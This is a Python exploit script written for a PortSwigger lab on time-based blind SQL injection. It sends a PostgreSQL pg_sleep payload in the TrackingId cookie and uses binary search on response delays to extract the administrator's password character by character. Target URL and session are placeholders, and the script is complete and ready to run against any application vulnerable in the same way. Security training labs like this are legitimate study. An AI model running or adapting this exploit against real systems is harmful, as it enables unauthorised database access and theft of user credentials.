#############################################################################################
#############################################################################################
####
#### Script used in time-based SQLi as this lab:
#### https://portswigger.net/web-security/sql-injection/blind/lab-time-delays-info-retrieval
####
#############################################################################################
#############################################################################################

import requests
import time

ALPHANUMERICALS = "0123456789abcdefghijklmnopqrstuvwxyz"
LOWER = '<'
GREATER = '>'
EQUAL = '='

URL = "[URL-COMES-HERE]"
SESSION = "[SESSION-COMES-HERE]"

# number of seconds
GOAL_VALUE = 6

def main():
    start_of_program = time.time()
    password = ""
    for i in range(1, 21):
        new_char = find_character(i, True)
        password += new_char

    print("-" * 20)
    print(f"Password is: {password}")
    print(f"Total time: {time.time() - start_of_program}")

def timer(func):
    def enhanced_func(*args, **kwargs):
        start_time = time.time()
        result = func(*args, **kwargs)
        end_time = time.time()
        return (end_time - start_time) > float(GOAL_VALUE)
    return enhanced_func

@timer
def check(i: int, command, c: str):
    if not command in ['<', '>', '=']: 
        raise ValueError("Wrong command")
    sql_injection = f"'||CASE WHEN (SELECT SUBSTRING(password, {i}, 1) FROM users WHERE username='administrator') {command} '{c}' THEN pg_sleep({GOAL_VALUE}) ELSE pg_sleep(0) END--"
    cookies = {
        "TrackingId": f"{sql_injection}",
        "session": SESSION
    }
    requests.get(URL, cookies=cookies)

def find_character(i, show) -> str:
    start_find_time = time.time()
    possible_characters = ALPHANUMERICALS
    tries = 0
    while True:
        mid_index = len(possible_characters)//2
        mid_char = possible_characters[mid_index]
        if len(possible_characters) == 1:
            break
        tries += 1
        if show:
            print(f"Try #{tries}, char: {mid_char}")
        if check(i, LOWER, mid_char):
            if show:
                print("- Is lower")
            possible_characters = possible_characters[:mid_index]
            continue
        elif check(i, GREATER, mid_char):
            if show:
                print("- Is greater")
            possible_characters = possible_characters[mid_index+1:]
            continue
        else:
            break
    if show:
        print(f"-- Character {i} is '{mid_char}', found in {(time.time() - start_find_time):.1f} seconds -")
    return mid_char

if __name__ == "__main__":
    main()